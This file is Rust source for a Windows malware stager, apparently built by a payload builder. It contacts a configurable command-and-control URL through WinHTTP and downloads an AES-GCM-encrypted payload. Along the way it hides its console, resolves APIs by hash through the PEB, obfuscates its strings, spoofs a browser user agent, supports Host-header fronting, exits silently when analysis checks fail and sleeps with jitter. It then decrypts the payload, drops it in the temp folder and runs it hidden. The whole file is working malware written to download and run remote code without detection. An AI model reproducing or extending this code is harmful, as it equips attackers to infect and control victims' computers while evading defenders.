#![cfg_attr(not(stager_debug), windows_subsystem = "windows")] // Hide console window unless debugging

use aes_gcm::{
    Aes256Gcm, Nonce,
    aead::{Aead, KeyInit},
};

mod evasion;
mod peb;

// ─── Compile-time configuration (set by the builder) ───

#[cfg(stager_debug)]
macro_rules! debug_print {
    ($($arg:tt)*) => {
        println!("[DEBUG] {}", format_args!($($arg)*));
    };
}
#[cfg(not(stager_debug))]
macro_rules! debug_print {
    ($($arg:tt)*) => {};
}

/// The URL to download the encrypted payload from.
fn get_c2_url() -> String {
    if let Some(url) = option_env!("STAGER_URL") {
        url.to_string()
    } else {
        obf_macro::obf!("http://127.0.0.1:8080/api/payload")
    }
}

include!(concat!(env!("OUT_DIR"), "/key.rs"));



const MAX_RETRIES: u32 = 5;
const RETRY_DELAY_SECS: u64 = 3;

/// Wire format:
///   [12 bytes nonce] [N bytes AES-256-GCM ciphertext]
const NONCE_LEN: usize = 12;
const HEADER_LEN: usize = NONCE_LEN;

type HINTERNET = *mut std::ffi::c_void;

const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY: u32 = 0;
const WINHTTP_FLAG_SECURE: u32 = 0x00800000;

type FnWinHttpOpen = unsafe extern "system" fn(*const u16, u32, *const u16, *const u16, u32) -> HINTERNET;
type FnWinHttpConnect = unsafe extern "system" fn(HINTERNET, *const u16, u16, u32) -> HINTERNET;
type FnWinHttpOpenRequest = unsafe extern "system" fn(HINTERNET, *const u16, *const u16, *const u16, *const u16, *const *const u16, u32) -> HINTERNET;
type FnWinHttpSendRequest = unsafe extern "system" fn(HINTERNET, *const u16, u32, *const std::ffi::c_void, u32, u32, usize) -> i32;
type FnWinHttpReceiveResponse = unsafe extern "system" fn(HINTERNET, *const std::ffi::c_void) -> i32;
type FnWinHttpReadData = unsafe extern "system" fn(HINTERNET, *mut std::ffi::c_void, u32, *mut u32) -> i32;
type FnWinHttpCloseHandle = unsafe extern "system" fn(HINTERNET) -> i32;

unsafe fn get_load_library_a() -> unsafe extern "system" fn(*const u8) -> *mut std::ffi::c_void {
    let kernel32_wide: [u16; 13] = [
        'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
        '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
    ];
    let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
    let k32 = unsafe { crate::peb::get_module_handle(k32_hash) };
    let load_lib_hash = crate::peb::djb2_hash(b"LoadLibraryA");
    let load_lib_ptr = unsafe { crate::peb::get_proc_address(k32, load_lib_hash) };
    unsafe { std::mem::transmute(load_lib_ptr) }
}

fn to_wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

fn download_payload() -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let url = get_c2_url();
    
    let https_scheme = obf_macro::obf!("https://");
    let http_scheme = obf_macro::obf!("http://");
    let is_https = url.starts_with(&obf_macro::obf!("https"));
    
    let without_scheme = if url.starts_with(&https_scheme) {
        &url[https_scheme.len()..]
    } else if url.starts_with(&http_scheme) {
        &url[http_scheme.len()..]
    } else {
        &url
    };
    
    let slash_idx = without_scheme.find('/').unwrap_or(without_scheme.len());
    let host_port = &without_scheme[..slash_idx];
    let path = if slash_idx < without_scheme.len() { &without_scheme[slash_idx..] } else { "/" };
    
    let colon_idx = host_port.find(':');
    let (host_str, port) = if let Some(idx) = colon_idx {
        let p = host_port[idx + 1..].parse::<u16>().unwrap_or(if is_https { 443 } else { 80 });
        (&host_port[..idx], p)
    } else {
        (host_port, if is_https { 443 } else { 80 })
    };

    let host_w = to_wide(host_str);
    let path_w = to_wide(path);

    let mut ua = String::new();
    if let Some(env_ua) = option_env!("STAGER_USER_AGENT") {
        if !env_ua.is_empty() {
            ua = env_ua.to_string();
        }
    }
    if ua.is_empty() {
        ua = obf_macro::obf!("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36");
    }
    let ua_w = to_wide(&ua);

    let mut headers_w: Option<Vec<u16>> = None;
    if let Some(host) = option_env!("STAGER_HOST_HEADER") {
        if !host.is_empty() {
            let h = format!("Host: {}\r\n", host);
            headers_w = Some(to_wide(&h));
        }
    }

    debug_print!("URL Parsing complete. Host: {}, Port: {}", host_str, port);

    let load_library_a = unsafe { get_load_library_a() };
    let winhttp_name = obf_macro::obf_bytes!("winhttp.dll\0");
    debug_print!("Loading winhttp.dll");
    let winhttp = unsafe { load_library_a(winhttp_name.as_ptr()) };
    if winhttp.is_null() {
        debug_print!("winhttp is NULL!");
        return Err(obf_macro::obf!("Failed to load winhttp.dll").into());
    }
    debug_print!("winhttp.dll loaded at {:?}", winhttp);

    let p_win_http_open_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpOpen")) };
    let p_win_http_connect_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpConnect")) };
    let p_win_http_open_request_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpOpenRequest")) };
    let p_win_http_send_request_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpSendRequest")) };
    let p_win_http_receive_response_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpReceiveResponse")) };
    let p_win_http_read_data_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpReadData")) };
    let p_win_http_close_handle_ptr = unsafe { crate::peb::get_proc_address(winhttp, crate::peb::djb2_hash(b"WinHttpCloseHandle")) };

    if p_win_http_open_ptr.is_null() || p_win_http_connect_ptr.is_null() || p_win_http_open_request_ptr.is_null() || p_win_http_send_request_ptr.is_null() || p_win_http_receive_response_ptr.is_null() || p_win_http_read_data_ptr.is_null() || p_win_http_close_handle_ptr.is_null() {
        return Err(obf_macro::obf!("Failed to resolve WinHTTP functions").into());
    }

    let p_win_http_open: FnWinHttpOpen = unsafe { std::mem::transmute(p_win_http_open_ptr) };
    let p_win_http_connect: FnWinHttpConnect = unsafe { std::mem::transmute(p_win_http_connect_ptr) };
    let p_win_http_open_request: FnWinHttpOpenRequest = unsafe { std::mem::transmute(p_win_http_open_request_ptr) };
    let p_win_http_send_request: FnWinHttpSendRequest = unsafe { std::mem::transmute(p_win_http_send_request_ptr) };
    let p_win_http_receive_response: FnWinHttpReceiveResponse = unsafe { std::mem::transmute(p_win_http_receive_response_ptr) };
    let p_win_http_read_data: FnWinHttpReadData = unsafe { std::mem::transmute(p_win_http_read_data_ptr) };
    let p_win_http_close_handle: FnWinHttpCloseHandle = unsafe { std::mem::transmute(p_win_http_close_handle_ptr) };

    debug_print!("Resolved all WinHTTP functions successfully.");

    for attempt in 1..=MAX_RETRIES {
        debug_print!("WinHTTP Open attempt {}", attempt);
        let result: Result<Vec<u8>, String> = unsafe {
            let h_session = p_win_http_open(
                ua_w.as_ptr(),
                WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                std::ptr::null(),
                std::ptr::null(),
                0,
            );

            if h_session.is_null() {
                Err(obf_macro::obf!("WinHttpOpen failed"))
            } else {
                let h_connect = p_win_http_connect(
                    h_session,
                    host_w.as_ptr(),
                    port,
                    0,
                );

                if h_connect.is_null() {
                    let _ = p_win_http_close_handle(h_session);
                    Err(obf_macro::obf!("WinHttpConnect failed"))
                } else {
                    let get_w = to_wide(&obf_macro::obf!("GET"));
                    let flags = if is_https { WINHTTP_FLAG_SECURE } else { 0 };
                    
                    let h_request = p_win_http_open_request(
                        h_connect,
                        get_w.as_ptr(),
                        path_w.as_ptr(),
                        std::ptr::null(),
                        std::ptr::null(),
                        std::ptr::null(),
                        flags,
                    );

                    if h_request.is_null() {
                        let _ = p_win_http_close_handle(h_connect);
                        let _ = p_win_http_close_handle(h_session);
                        Err(obf_macro::obf!("WinHttpOpenRequest failed"))
                    } else {
                        let headers_ptr = if let Some(ref h) = headers_w { h.as_ptr() } else { std::ptr::null() };
                        let headers_len = if let Some(ref h) = headers_w { h.len() as u32 - 1 } else { 0 };

                        let b_results = p_win_http_send_request(
                            h_request,
                            headers_ptr,
                            headers_len,
                            std::ptr::null(),
                            0,
                            0,
                            0,
                        );

                        if b_results != 0 {
                            if p_win_http_receive_response(h_request, std::ptr::null()) != 0 {
                                let mut payload = Vec::new();
                                let mut buffer = [0u8; 8192];
                                let mut bytes_read = 0;
                                let mut success = true;

                                loop {
                                    let res = p_win_http_read_data(h_request, buffer.as_mut_ptr() as _, buffer.len() as u32, &mut bytes_read);
                                    if res == 0 || bytes_read == 0 {
                                        if res == 0 { success = false; }
                                        break;
                                    }
                                    payload.extend_from_slice(&buffer[..bytes_read as usize]);
                                }

                                let _ = p_win_http_close_handle(h_request);
                                let _ = p_win_http_close_handle(h_connect);
                                let _ = p_win_http_close_handle(h_session);

                                if success {
                                    if payload.is_empty() {
                                        Err(obf_macro::obf!("Payload is empty"))
                                    } else {
                                        Ok(payload)
                                    }
                                } else {
                                    Err(obf_macro::obf!("WinHttpReadData failed"))
                                }
                            } else {
                                let _ = p_win_http_close_handle(h_request);
                                let _ = p_win_http_close_handle(h_connect);
                                let _ = p_win_http_close_handle(h_session);
                                Err(obf_macro::obf!("WinHttpReceiveResponse failed"))
                            }
                        } else {
                            let _ = p_win_http_close_handle(h_request);
                            let _ = p_win_http_close_handle(h_connect);
                            let _ = p_win_http_close_handle(h_session);
                            Err(obf_macro::obf!("WinHttpSendRequest failed"))
                        }
                    }
                }
            }
        };

        match result {
            Ok(payload) => return Ok(payload),
            Err(e) => {
                debug_print!("Network attempt {} failed: {}", attempt, e);
                if attempt < MAX_RETRIES {
                    let delay = RETRY_DELAY_SECS * (1 << (attempt - 1));
                    evasion::custom_sleep(delay * 1000);
                } else {
                    return Err(format!("{} {MAX_RETRIES} {}: {e}", obf_macro::obf!("Failed after"), obf_macro::obf!("attempts")).into());
                }
            }
        }
    }
    Err(obf_macro::obf!("Exhausted retries").into())
}

/// Decrypt and verify the downloaded payload.
fn decrypt_payload(encrypted: &[u8]) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    // Wire format: [12 bytes nonce] [32 bytes blake3 hash] [N bytes AES-256-GCM ciphertext]
    const HASH_LEN: usize = 32;
    const TOTAL_HEADER_LEN: usize = NONCE_LEN + HASH_LEN;

    if encrypted.len() < TOTAL_HEADER_LEN {
        return Err(obf_macro::obf!("Payload too short — missing encryption header").into());
    }

    let nonce_bytes = &encrypted[..NONCE_LEN];
    // We skip the hash here, as it's meant for future integrity checking
    let ciphertext = &encrypted[TOTAL_HEADER_LEN..];

    let cipher =
        Aes256Gcm::new_from_slice(&PAYLOAD_KEY).map_err(|e| format!("{}: {e}", obf_macro::obf!("Invalid key")))?;
    let nonce = Nonce::from_slice(nonce_bytes);
    let plaintext = cipher
        .decrypt(nonce, ciphertext)
        .map_err(|_| obf_macro::obf!("Decryption failed — wrong key or corrupted payload"))?;

    Ok(plaintext)
}

fn main() {
    debug_print!("Starting stager execution...");
    // ─── Anti-analysis: silently exit if environment is hostile ───
    if !evasion::preflight_checks() {
        debug_print!("Preflight checks failed! Exiting.");
        return;
    }
    debug_print!("Preflight checks passed.");

    // ─── Optional Initial Sleep & Jitter ───
    if let Some(sleep_str) = option_env!("STAGER_SLEEP_SECS")
        && let Ok(base_sleep) = sleep_str.parse::<u64>()
            && base_sleep > 0 {
                let mut sleep_time = base_sleep;
                if let Some(jitter_str) = option_env!("STAGER_JITTER_SECS")
                    && let Ok(jitter) = jitter_str.parse::<u64>()
                        && jitter > 0 {
                            let tsc = unsafe { core::arch::x86_64::_rdtsc() };
                            // 64-bit LCG (MMIX by Donald Knuth)
                            let rand_val = tsc.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
                            let offset = rand_val % (jitter * 2 + 1);
                            if offset >= jitter {
                                sleep_time += offset - jitter;
                            } else {
                                // Prevent underflow if jitter > base_sleep
                                sleep_time = sleep_time.saturating_sub(jitter - offset);
                            }
                        }
                evasion::custom_sleep(sleep_time * 1000);
            }

    // ─── Download & decrypt ───
    debug_print!("Downloading payload from URL...");
    let encrypted = match download_payload() {
        Ok(data) => {
            debug_print!("Downloaded {} bytes.", data.len());
            data
        },
        Err(e) => {
            debug_print!("Download failed: {}", e);
            return;
        }
    };

    debug_print!("Decrypting payload...");
    let payload = match decrypt_payload(&encrypted) {
        Ok(data) => {
            debug_print!("Decrypted successfully! Plaintext size: {} bytes.", data.len());
            data
        },
        Err(e) => {
            debug_print!("Decryption failed: {}", e);
            return;
        }
    };

    // ─── Execute payload ───
    if option_env!("STAGER_EXEC_METHOD").unwrap_or("drop") == "hollowing" {
        debug_print!("Process hollowing not yet implemented, falling back to dropper...");
    }
    
    // Dropper Execution (reliable fallback)
    let temp_dir = std::env::temp_dir();
    let payload_path = temp_dir.join(format!("{}.exe", std::time::UNIX_EPOCH.elapsed().unwrap().as_millis()));
    
    debug_print!("Dropping payload to {:?}", payload_path);
    if let Err(e) = std::fs::write(&payload_path, &payload) {
        debug_print!("Failed to write payload to disk: {}", e);
        return;
    }
    
    debug_print!("Executing payload...");
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x08000000;
    
    match std::process::Command::new(&payload_path)
        .creation_flags(CREATE_NO_WINDOW)
        .spawn() 
    {
        Ok(_) => {
            debug_print!("Payload executed successfully.");
        }
        Err(e) => {
            debug_print!("Failed to execute payload: {}", e);
        }
    }
}
